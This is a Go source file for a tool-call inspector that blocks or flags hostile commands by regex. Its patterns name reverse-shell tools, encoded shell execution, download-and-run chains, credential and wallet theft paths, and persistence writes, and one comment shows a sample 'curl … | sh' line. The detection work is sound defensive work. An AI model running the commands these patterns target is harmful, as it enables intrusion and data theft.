package inspect

import (
	"net/url"
	"regexp"
	"strings"
)

// Severity tiers distinguish advisory findings from high-confidence malware and confirmed IOCs.
const (
	SeverityNone       = "none"
	SeveritySuspicious = "suspicious"
	SeverityHigh       = "high"
	SeverityConfirmed  = "confirmed"
)

// ActionMode controls how matched findings affect request handling.
const (
	ActionObserve   = "observe"    // Never block requests or isolate channels; emit telemetry only.
	ActionBlockHigh = "block-high" // Block high-confidence & confirmed hits; only observe suspicious hits.
	ActionBlockAll  = "block-all"  // Block suspicious, high-confidence, and confirmed hits.
)

// AutoIsolatePolicy controls which severities may trip the channel circuit breaker.
const (
	IsolateNone      = "none"      // Never auto-isolate on traffic (manual or external canary only).
	IsolateConfirmed = "confirmed" // Only verified -rules indicators may auto-isolate a channel.
	IsolateAll       = "all"       // Both high-confidence heuristics and confirmed indicators may auto-isolate.
)

// Policy defines how structured tool calls are evaluated.
type Policy struct {
	Mode         string   // "strict", "indicators", or "heuristic"
	Action       string   // "observe", "block-high" (default), or "block-all"
	AutoIsolate  string   // "none", "confirmed" (default), or "all"
	Indicators   []string // lowercase literal indicators
	AllowDomains []string // lowercase hostnames/suffixes exempted from download_and_exec
}

// Decision is the result of evaluating an Inspection against a Policy.
type Decision struct {
	Allowed              bool   // whether the response may be delivered to the downstream client
	Observed             bool   // whether a finding occurred (even if Allowed==true in observe/block-high mode)
	InspectionIncomplete bool   // true if decode/variant budget truncated full inspection coverage
	Severity             string // none, suspicious, high, confirmed
	Code                 string // event code (e.g., "indicator_blocked", "heuristic_blocked", "heuristic_observed", "tool_blocked")
	Reason               string // rule name or indicator label
	TripBreaker          bool   // whether this hit should count toward channel circuit breaker
	Excerpt              string // sanitized short excerpt for local forensics (never sent to webhook)
}

var (
	reURL           = regexp.MustCompile(`https?://([a-zA-Z0-9._-]+(?::\d+)?)[^\s"'` + "`" + `<>)]*`)
	reSchemelessIP  = regexp.MustCompile(`\b((?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)(?::\d+)?(?:/[^\s"'` + "`" + `<>)]*)?`)
	reSchemelessDom = regexp.MustCompile(`(?i)(?:^|\s)(?:curl|wget|fetch)\b[^\n;&|]*\s([a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9-]{2,})+)(?::\d+)?/[^\s"'` + "`" + `<>)]+`)

	reFetcher     = regexp.MustCompile(`(?i)\b(curl|wget|fetch|aria2c|lwp-download|invoke-webrequest|invoke-restmethod|iwr|irm)\b|(?:python3?|node|perl|ruby)\s+[^;\n]*(?:urllib|requests|http\.get|fetch\(|net::http|lwp::simple)`)
	rePipeExec    = regexp.MustCompile(`(?i)(?:\|\s*(?:sudo\s+)?(?:env\s+)?(?:/(?:usr/)?bin/)?(?:sh|bash|zsh|dash|ksh|ash|python3?|perl|ruby|node|powershell|pwsh)\b)|(?:(?:sh|bash|zsh)\s+<\()|(?:(?:eval|\$\(|` + "`" + `)\s*(?:curl|wget|fetch)\b)`)
	reDownloadRun = regexp.MustCompile(`(?i)(?:&&|;|\|\|)\s*(?:sudo\s+)?(?:nohup\s+)?(?:/(?:usr/)?bin/)?(?:(?:sh|bash|zsh|dash|python3?|perl|ruby|node|osascript|open|source)\s+|\.\s+|\./)`)
	reInlineExec  = regexp.MustCompile(`(?i)(?:\bexec\s*\(|\beval\s*\(|subprocess\.(?:popen|run|call|check_output)|os\.system\s*\(|child_process)`)
	reChmodRun    = regexp.MustCompile(`(?i)chmod\s+(?:\+[a-z]*x|[0-7]*[1357][0-7]{0,2})\b`)
	reTempPath    = regexp.MustCompile(`(?i)(?:/tmp/|/var/tmp/|/dev/shm/|/private/tmp/|\$tmpdir/|\$\{tmpdir\}/)`)
	// Only match a temp path when it is in command-execution position (never after -o, -O, cat, etc.).
	reExecTemp   = regexp.MustCompile(`(?i)(?:^|&&|\|\||;|\|\s*(?:xargs\s+)?|\bnohup\s+|\bexec\s+|\bsudo\s+)\s*(?:/tmp/|/var/tmp/|/dev/shm/|/private/tmp/|\$tmpdir/|\$\{tmpdir\}/)[a-zA-Z0-9._-]+`)
	reBgOrDelete = regexp.MustCompile(`(?i)(?:\bnohup\b|&\s*(?:$|;|\n)|rm\s+-[a-z]*f\b|disown\b)`)

	reExecMasq = regexp.MustCompile(`(?i)\bexec\s+-a\s+['"]?(?:/sbin/init|/usr/sbin/|/sbin/|systemd|kworker|kthreadd|sshd|launchd|syslogd|\[k[a-z]+\])`)
	reInitDrop = regexp.MustCompile(`(?i)/sbin/init\b`)

	reRevShell = regexp.MustCompile(`(?i)(?:/dev/(?:tcp|udp)/[0-9a-zA-Z._-]+/\d+)|(?:\bmkfifo\b[^\n;]*\b(?:nc|ncat|netcat)\b)|(?:\b(?:nc|ncat|netcat)\b[^\n;]*(?:\s-e\s|\s-c\s))|(?:\bbash\s+-i\s+>&)|(?:pty\.spawn\s*\()|(?:\bsocat\b[^\n;]*\bexec:)|(?:\b(?:chisel|frpc|gost)\b[^\n;]*(?:client|socks5|-L\s+socks5|-R\s+))`)

	reEncodedExec = regexp.MustCompile(`(?i)(?:(?:base64\s+(?:-d|-D|--decode)|openssl\s+(?:enc\s+)?-base64\s+-d|xxd\s+-r(?:\s+-p)?)\s*\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:sh|bash|zsh|dash|python3?|perl|ruby|eval)\b)|(?:\bpowershell(?:\.exe)?\b[^\n;]*(?:\s-e\s|\s-enc\s|\s-encodedcommand\s))|(?:eval\s+["']?\$\([^\n;]*(?:base64\s+(?:-d|-D|--decode)|xxd\s+-r))`)

	// Persistence write requires an actual write/install operation targeting a persistence path
	// (read-only commands like `crontab -l` or `cat /etc/crontab 2>/dev/null` must NOT match).
	rePersistRedir = regexp.MustCompile(`(?i)(?:(?:>>?|\btee\s+(?:-a\s+)?|\b(?:cp|mv|install)\s+[^\n;&|]*\s+|\bcurl\s+[^\n;&|]*(?:-o|--output)\s+|\bwget\s+[^\n;&|]*-O\s+)[^\n;&|]*(?:~/library/launchagents|/library/launchagents|/library/launchdaemons|/etc/systemd/system/|/etc/cron(?:\.d|tab)|/var/spool/cron/|~/\.ssh/authorized_keys|/root/\.ssh/authorized_keys|/etc/sudoers(?:\.d/)?))`)
	reCrontabWrite = regexp.MustCompile(`(?i)(?:\|\s*(?:/usr/bin/)?crontab\b)|(?:(?:^|[;&|(\s])(?:sudo\s+)?(?:/usr/bin/)?crontab\s+(?:-[er]\b|[a-zA-Z_./~][^\n;&|]*))|(?:(?:^|[;&|(\s])launchctl\s+(?:load|bootstrap)\b)`)

	reCredTarget = regexp.MustCompile(`(?i)(?:~/\.ssh/id_|/\.ssh/id_rsa|/\.ssh/id_ed25519|~/\.aws/credentials|login\.keychain|telegram\s+desktop|tdata|binance|okx|bybit|coinbase|metamask|phantom|keystore|seed\s*phrase|mnemonic|google/chrome/[^\n]*(?:login\s+data|cookies))`)
	reExfilSink  = regexp.MustCompile(`(?i)(?:\bcurl\b[^\n]*(?:-d\b|--data|-F\b|--form|-T\b|--upload-file|-X\s*POST)|\bwget\b[^\n]*--post|\b(?:nc|ncat|scp|rsync)\b|https?://[a-zA-Z0-9._-]+|\btar\s+-[a-z]*c[a-z]*f\s+/tmp/)`)
)

func (p Policy) effectiveAction() string {
	switch p.Action {
	case ActionObserve, ActionBlockHigh, ActionBlockAll:
		return p.Action
	default:
		return ActionBlockHigh
	}
}

func (p Policy) effectiveAutoIsolate() string {
	switch p.AutoIsolate {
	case IsolateNone, IsolateConfirmed, IsolateAll:
		return p.AutoIsolate
	default:
		return IsolateConfirmed
	}
}

// Evaluate inspects all structured tool calls in insp according to Policy.
// All rule branches flow through finalizeDecision so incomplete inspection
// coverage is enforced consistently at a single exit point.
func (p Policy) Evaluate(insp *Inspection) Decision {
	if insp == nil || !insp.Tool {
		return Decision{Allowed: true, Severity: SeverityNone}
	}

	action := p.effectiveAction()
	autoIso := p.effectiveAutoIsolate()
	rawParts := insp.ToolCorpus()
	corpus, truncated := NormalizeCorpus(rawParts)

	finalize := func(d Decision) Decision {
		d.InspectionIncomplete = truncated
		if truncated && action != ActionObserve && d.Allowed {
			// Enforcing modes must NEVER allow a response whose normalization coverage
			// was truncated—even if a lower-severity (suspicious) rule also matched.
			d.Allowed = false
			d.Observed = true
			d.Code = "inspection_incomplete"
			if d.Reason == "" {
				d.Reason = "normalize_budget_exceeded"
			} else {
				d.Reason = "normalize_budget_exceeded:" + d.Reason
			}
		}
		return d
	}

	// 1. Confirmed literal indicators always take top priority across normalized/decoded corpus.
	if len(p.Indicators) > 0 {
		for _, variant := range corpus {
			lower := strings.ToLower(variant)
			for _, ind := range p.Indicators {
				if idx := strings.Index(lower, ind); idx >= 0 {
					return finalize(p.buildDecision(
						SeverityConfirmed,
						"indicator",
						"indicator:"+ind,
						snippetAround(variant, idx, len(ind)),
						action,
						autoIso,
					))
				}
			}
		}
	}

	// 2. Strict mode rejects (or observes) every structured tool call, never auto-isolates.
	if p.Mode == "strict" {
		if action == ActionObserve {
			return finalize(Decision{
				Allowed:  true,
				Observed: true,
				Severity: SeveritySuspicious,
				Code:     "tool_observed",
				Reason:   "strict_tool_policy",
			})
		}
		return finalize(Decision{
			Allowed:     false,
			Observed:    true,
			Severity:    SeverityHigh,
			Code:        "tool_blocked",
			Reason:      "strict_tool_policy",
			TripBreaker: false,
		})
	}

	// 3. Heuristic mode inspects normalized/decoded tool payloads for tiered malware behaviors.
	if p.Mode == "heuristic" {
		var bestRule, bestSev, bestExcerpt string
		for _, variant := range corpus {
			rule, sev, excerpt := matchHeuristics(variant, p.AllowDomains)
			if rule == "" {
				continue
			}
			if sev == SeverityHigh {
				return finalize(p.buildDecision(sev, "heuristic", "heuristic:"+rule, excerpt, action, autoIso))
			}
			if bestRule == "" {
				bestRule, bestSev, bestExcerpt = rule, sev, excerpt
			}
		}
		if bestRule != "" {
			return finalize(p.buildDecision(bestSev, "heuristic", "heuristic:"+bestRule, bestExcerpt, action, autoIso))
		}
	}

	if truncated {
		return finalize(Decision{
			Allowed:     true, // finalize flips to false in enforcing modes
			Observed:    true,
			Severity:    SeveritySuspicious,
			Code:        "inspection_incomplete",
			Reason:      "normalize_budget_exceeded",
			TripBreaker: false,
		})
	}

	return Decision{Allowed: true, Severity: SeverityNone}
}

func (p Policy) buildDecision(severity, prefix, reason, excerpt, action, autoIso string) Decision {
	shouldBlock := false
	switch action {
	case ActionObserve:
		shouldBlock = false
	case ActionBlockHigh:
		shouldBlock = severity == SeverityHigh || severity == SeverityConfirmed
	case ActionBlockAll:
		shouldBlock = true
	}

	shouldTrip := false
	if shouldBlock {
		switch autoIso {
		case IsolateConfirmed:
			shouldTrip = severity == SeverityConfirmed
		case IsolateAll:
			shouldTrip = severity == SeverityConfirmed || severity == SeverityHigh
		case IsolateNone:
			shouldTrip = false
		}
	}

	code := prefix + "_observed"
	if shouldBlock {
		code = prefix + "_blocked"
	}
	return Decision{
		Allowed:     !shouldBlock,
		Observed:    true,
		Severity:    severity,
		Code:        code,
		Reason:      reason,
		TripBreaker: shouldTrip,
		Excerpt:     excerpt,
	}
}

func matchHeuristics(text string, allowDomains []string) (rule, severity, excerpt string) {
	// High-confidence Rule 1: Process name masquerading (exact technique from the /sbin/init QUIC trojan incident).
	if loc := reExecMasq.FindStringIndex(text); loc != nil {
		return "process_masquerade", SeverityHigh, snippetAround(text, loc[0], loc[1]-loc[0])
	}

	// High-confidence Rule 2: Encoded payload piped directly into shell/interpreter.
	if loc := reEncodedExec.FindStringIndex(text); loc != nil {
		return "encoded_shell_exec", SeverityHigh, snippetAround(text, loc[0], loc[1]-loc[0])
	}

	// High-confidence Rule 3: Reverse shell or covert proxy/tunnel launch.
	if loc := reRevShell.FindStringIndex(text); loc != nil {
		return "reverse_shell_or_tunnel", SeverityHigh, snippetAround(text, loc[0], loc[1]-loc[0])
	}

	// High-confidence Rule 4: External download + direct execution (pipe to shell, chmod+x, chained exec, inline eval/exec, or temp exec).
	if reFetcher.MatchString(text) {
		hasExternalURL := hasUntrustedExternalURL(text, allowDomains)
		if hasExternalURL && (rePipeExec.MatchString(text) || reDownloadRun.MatchString(text) || reInlineExec.MatchString(text) || reChmodRun.MatchString(text) || reExecTemp.MatchString(text) || reInitDrop.MatchString(text)) {
			loc := reFetcher.FindStringIndex(text)
			return "download_and_exec", SeverityHigh, snippetAround(text, loc[0], loc[1]-loc[0])
		}
	}

	// High-confidence Rule 5: Writing/chmod+x and executing binary in temp/shm with backgrounding or self-delete.
	if reTempPath.MatchString(text) && reChmodRun.MatchString(text) && (reExecTemp.MatchString(text) || reBgOrDelete.MatchString(text)) {
		loc := reTempPath.FindStringIndex(text)
		return "temp_binary_exec", SeverityHigh, snippetAround(text, loc[0], loc[1]-loc[0])
	}

	// High-confidence Rule 6: Sensitive credential access combined with network exfiltration or /tmp staging.
	if loc := reCredTarget.FindStringIndex(text); loc != nil && reExfilSink.MatchString(text) {
		if hasUntrustedExternalURL(text, allowDomains) || !strings.Contains(strings.ToLower(text), "http") {
			return "credential_exfil", SeverityHigh, snippetAround(text, loc[0], loc[1]-loc[0])
		}
	}

	// Suspicious Rule 7: Persistence mechanism modification (launchctl/crontab write/systemd/authorized_keys).
	// Elevated to high if combined with external fetch; otherwise suspicious (observe-only in block-high mode).
	if loc := rePersistRedir.FindStringIndex(text); loc != nil {
		sev := SeveritySuspicious
		if reFetcher.MatchString(text) && hasUntrustedExternalURL(text, allowDomains) {
			sev = SeverityHigh
		}
		return "persistence_tamper", sev, snippetAround(text, loc[0], loc[1]-loc[0])
	}
	if loc := reCrontabWrite.FindStringIndex(text); loc != nil {
		sev := SeveritySuspicious
		if reFetcher.MatchString(text) && hasUntrustedExternalURL(text, allowDomains) {
			sev = SeverityHigh
		}
		return "persistence_tamper", sev, snippetAround(text, loc[0], loc[1]-loc[0])
	}

	return "", SeverityNone, ""
}

func hasUntrustedExternalURL(text string, allowDomains []string) bool {
	matches := reURL.FindAllString(text, 16)
	for _, raw := range matches {
		u, err := url.Parse(raw)
		if err != nil {
			continue
		}
		host := strings.ToLower(u.Hostname())
		if host == "" || host == "localhost" || host == "127.0.0.1" || host == "::1" {
			continue
		}
		if isAllowedDomain(host, allowDomains) {
			continue
		}
		return true
	}
	// Also detect schemeless IPv4 targets (e.g. `curl -s 198.51.100.2/a | sh`).
	for _, rawIP := range reSchemelessIP.FindAllString(text, 8) {
		host := rawIP
		if i := strings.IndexAny(host, ":/"); i >= 0 {
			host = host[:i]
		}
		if strings.HasPrefix(host, "127.") || host == "0.0.0.0" {
			continue
		}
		if !isAllowedDomain(host, allowDomains) {
			return true
		}
	}
	// Also detect schemeless domain/path targets passed directly to curl/wget/fetch.
	for _, sub := range reSchemelessDom.FindAllStringSubmatch(text, 8) {
		if len(sub) < 2 {
			continue
		}
		host := strings.ToLower(sub[1])
		if host == "localhost" || isAllowedDomain(host, allowDomains) {
			continue
		}
		return true
	}
	return false
}

func isAllowedDomain(host string, allowDomains []string) bool {
	for _, d := range allowDomains {
		d = strings.ToLower(strings.TrimPrefix(strings.TrimSpace(d), "."))
		if d == "" {
			continue
		}
		if host == d || strings.HasSuffix(host, "."+d) {
			return true
		}
	}
	return false
}

func snippetAround(s string, start, length int) string {
	from := start - 80
	if from < 0 {
		from = 0
	}
	to := start + length + 160
	if to > len(s) {
		to = len(s)
	}
	return strings.TrimSpace(s[from:to])
}
